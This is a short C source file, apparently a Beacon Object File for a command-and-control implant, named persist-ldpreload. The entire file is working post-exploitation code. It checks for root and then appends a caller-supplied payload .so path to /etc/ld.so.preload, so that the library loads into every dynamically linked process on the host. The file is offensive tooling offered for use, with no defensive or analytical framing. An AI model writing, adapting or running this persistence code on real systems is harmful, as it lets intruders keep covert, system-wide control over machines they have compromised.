/*
 * persist-ldpreload - append a shared object path to /etc/ld.so.preload (root)
 * str: path to existing .so on disk
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include "beacon.h"

void go(char* args, int len)
{
    datap parser;
    BeaconDataParse(&parser, args, len);
    int   slen = 0;
    char* path = BeaconDataExtract(&parser, &slen);
    if (!path || !path[0]) {
        BeaconPrintf(CALLBACK_ERROR, "Usage: str:/full/path/to/payload.so\n");
        return;
    }
    if (access(path, R_OK) != 0) {
        BeaconPrintf(CALLBACK_ERROR, "path not readable: %s\n", path);
        return;
    }
    if (geteuid() != 0) {
        BeaconPrintf(CALLBACK_ERROR, "requires root to modify /etc/ld.so.preload\n");
        return;
    }

    FILE* f = fopen("/etc/ld.so.preload", "a");
    if (!f) {
        BeaconPrintf(CALLBACK_ERROR, "cannot open /etc/ld.so.preload\n");
        return;
    }
    fprintf(f, "%s\n", path);
    fclose(f);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] appended to /etc/ld.so.preload: %s\n", path);
}